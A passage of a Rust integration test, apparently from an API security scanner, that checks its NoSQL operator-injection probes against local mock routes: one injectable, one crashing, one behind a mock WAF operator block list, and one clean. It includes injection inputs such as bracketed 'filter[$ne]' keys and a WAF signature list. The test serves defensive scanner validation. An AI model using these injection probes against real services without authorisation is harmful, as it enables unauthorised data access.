                     blocked_ops: &'static [&'static str]| {
            move |raw: axum::extract::RawQuery, Query(pairs): Query<Vec<(String, String)>>| {
                let s = seen.clone();
                async move {
                    let qs = raw.0.unwrap_or_default();
                    s.0.lock().unwrap().push(qs.clone());
                    if blocked_ops
                        .iter()
                        .any(|op| qs.contains(&format!("%24{op}%5D")))
                    {
                        return (
                            StatusCode::FORBIDDEN,
                            Json(json!({"error": "Request rejected by web application firewall", "rule": "94210000-sqli"})),
                        )
                            .into_response();
                    }
                    if ignores_operators {
                        return (
                            StatusCode::OK,
                            Json(json!({"items": [{"sku": "widget-alpha"}, {"sku": "widget-beta"}, {"sku": "widget-gamma"}]})),
                        )
                            .into_response();
                    }
                    match eval_filter(&pairs, typed) {
                        Ok(rows) => (
                            StatusCode::OK,
                            Json(json!({"items": rows.iter().map(|r| json!({"sku": r})).collect::<Vec<_>>()})),
                        )
                            .into_response(),
                        Err(()) => (
                            StatusCode::INTERNAL_SERVER_ERROR,
                            Json(json!({"name": "CastError", "message": "Cast to String failed for value \"[object Object]\" at path \"filter\""})),
                        )
                            .into_response(),
                    }
                }
            }
        };

        let rt = tokio::runtime::Runtime::new().unwrap();
        let (url, seen_unsafe, seen_cast, seen_clean, seen_waf) = rt.block_on(async {
            let (a, b, c, d) = (
                Seen::default(),
                Seen::default(),
                Seen::default(),
                Seen::default(),
            );
            let app = Router::new()
                .route("/unsafe", get(route(a.clone(), false, false, &[])))
                .route("/cast", get(route(b.clone(), true, false, &[])))
                .route(
                    "/waf",
                    // `$eq` and `$lt` are refused, `$ne` and `$gt` are not: one half of every pair
                    // is blocked by the signature rule, the other half answers normally.
                    get(route(d.clone(), false, false, &["eq", "lt"])),
                )
                .route("/clean", get(route(c.clone(), false, true, &[])));
            let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
            let addr = listener.local_addr().unwrap();
            tokio::spawn(async move { axum::serve(listener, app).await.unwrap() });
            (format!("http://{addr}"), a, b, c, d)
        });

        let param = || json!([{"name": "filter", "in": "query", "schema": {"type": "string"}}]);
        let paths = ["/unsafe", "/cast", "/waf", "/clean"];
        let doc = SpecDoc {
            base_path: "".into(),
            source: "openapi.json".into(),
            doc: json!({"openapi": "3.0.3", "info": {"title": "T", "version": "1"}, "paths": {
                "/unsafe": {"get": {"parameters": param()}},
                "/cast": {"get": {"parameters": param()}},
                "/waf": {"get": {"parameters": param()}},
                "/clean": {"get": {"parameters": param()}}
            }}),
            ops: paths
                .iter()
                .map(|p| Op {
                    method: "GET".into(),
                    path: (*p).into(),
                    operation_id: None,
                    secured: false,
                    has_body: false,
                })
                .collect(),
        };
        let mut d = Discovery::default();
        d.spec = Some(doc);
        let creds = Credentials::none();

        let mut cases = plan_injection_attacks(&d, &creds, Depth::Standard);
        for (c, i) in cases.iter_mut().zip(0..) {
            c.id = format!("NSQ-{i:03}");
        }
        let nosql: Vec<_> = cases
            .iter()
            .filter(|c| c.title.starts_with("NoSQL operator differential"))
            .cloned()
            .collect();
        assert_eq!(
            nosql.len(),
            paths.len() * 2,
            "two pairs per route x {} routes: {:?}",
            paths.len(),
            cases.iter().map(|c| &c.title).collect::<Vec<_>>()
        );
        assert!(
            nosql.iter().any(|c| c.title.contains("(independent twin)")),
            "an independently built second pair must be planned"
        );
        for c in &nosql {
            let Some(ProbeOracle::BooleanDiff {
                baseline_payload,
                false_payload,
            }) = &c.probe_oracle
            else {
                unreachable!("filtered by title above");
            };
            let true_pl = c.payload.clone().unwrap();
            // Same length, differing only in the operator: a length gap is a second,
            // uncontrollable difference and the judge compares bodies.
            assert_eq!(
                true_pl.chars().count(),
                false_payload.chars().count(),
                "{} drifted apart",
                c.title
            );
            assert!(
                baseline_payload.contains("filter=") && !baseline_payload.contains("[$"),
                "the baseline must be a plain value, not an operator: {baseline_payload}"
            );
            assert!(
                true_pl.contains("filter["),
                "the operator must travel as a bracketed key, not inside a value: {true_pl}"
            );
        }

        let mut budget = RunBudget::new(300, 300, std::time::Duration::from_secs(60), 50.0);
        let results = execute_cases_gated(&cases, &url, &ExecOptions::default(), &mut budget, None);

        // Measured first (the repo's rule): which pairs actually toggled, in each route.
        let dump = || {
            results
                .iter()
                .filter(|r| r.title.starts_with("NoSQL operator differential"))
                .map(|r| {
                    format!(
                        "{} {} -> {} {:?} obs {:?} {:?}",
                        r.component,
                        r.case_id,
                        r.status,
                        r.oracle.as_ref().map(|o| o.verdict),
                        r.response_status,
                        r.oracle
                            .as_ref()
                            .map(|o| o
                                .checks
                                .iter()
                                .map(|k| (k.code.clone(), format!("{:?}", k.verdict)))
                                .collect::<Vec<_>>())
                            .unwrap_or_default()
                    )
                })
                .collect::<Vec<_>>()
                .join("\n")
        };
        println!("MEASURED\n{}", dump());

        // Checks the *verdict*, not merely that the code appears: an unevaluated pair still
        // carries `blind_boolean_injection` as a Pass, and treating that as "not credited" would
        // make the negative assertions pass without the gate ever having fired.
        let credited = |path: &str, code: &str| {
            results.iter().any(|r| {
                r.component == path
                    && r.status == "FAIL"
                    && r.oracle.as_ref().is_some_and(|o| {
                        o.checks
                            .iter()
                            .any(|k| k.code == code && k.verdict == Verdict::Fail)
                    })
            })
        };
        let unevaluated_count = |path: &str| {
            results
                .iter()
                .filter(|r| r.component == path && r.title.starts_with("NoSQL operator"))
                .filter(|r| {
                    r.oracle.as_ref().is_some_and(|o| {
                        o.checks
                            .iter()
                            .any(|k| k.code == "boolean_differential_unevaluated")
                    })
                })
                .count()
        };

        // 1. the injectable route is credited as a boolean differential ...
        assert!(
            credited("/unsafe", "blind_boolean_injection"),
            "a route that interprets bracketed operators must be reported:\n{}",
            dump()
        );
        // 2. the crashing route is never credited, and says why it could not be judged ...
        assert!(
            !credited("/cast", "blind_boolean_injection"),
            "a CastError 500 on one side of the pair was scored as injection:\n{}",
            dump()
        );
        assert!(
            results.iter().any(|r| r.component == "/cast"
                && r.oracle.as_ref().is_some_and(|o| {
                    o.checks
                        .iter()
                        .any(|k| k.code == "boolean_differential_unevaluated")
                })),
            "the report must state the differential could not be compared:\n{}",
            dump()
        );
        // 2b. the WAF case is the dangerous one: the *false* half of every pair is refused while
        // the true half answers, so "the pair differed" is entirely an artefact of the rule list.
        // Without the gate this route is reported as two Critical injections. It also proves the
        // gate does not over-refuse: `/unsafe` on the very same run still gets credited.
        assert!(
            !credited("/waf", "blind_boolean_injection"),
            "a differential whose false half was blocked by a WAF rule was credited as injection:\n{}",
            dump()
        );
        assert_eq!(
            unevaluated_count("/waf"),
            2,
            "both pairs on the WAF route must be reported as not evaluated:\n{}",
            dump()
        );
        assert_eq!(
            unevaluated_count("/cast"),
            2,
            "a route that 500s on every operator must say it was not tested, not look clean:\n{}",
            dump()
        );

        // 3. the route that ignores the operator stays clean.
        assert!(
            !results
                .iter()
                .any(|r| r.component == "/clean" && r.status == "FAIL"),
            "the parameterised route must never fail:\n{}",
            dump()
        );

        // 4. non-vacuity: an operator key really reached each route as a *parameter*.
        for (label, seen) in [
            ("/unsafe", &seen_unsafe),
            ("/cast", &seen_cast),
            ("/waf", &seen_waf),
            ("/clean", &seen_clean),
        ] {
            let logged = seen.0.lock().unwrap().clone();
            assert!(
                !logged.is_empty(),
                "{label} was never probed, so nothing was measured"
            );
            assert!(
                logged
                    .iter()
                    .any(|q| q.contains("filter%5B%24ne%5D") || q.contains("filter%5B%24gt%5D")),
                "{label} never received a bracketed operator key, so a differential here would \
                 prove nothing about the wire format; saw {logged:?}"
            );
            assert!(
                !logged.iter().any(|q| q.starts_with("q=filter%5B")),
                "{label}: the operator was demoted to a free-text `q=` value; saw {logged:?}"
            );
        }
    }
}
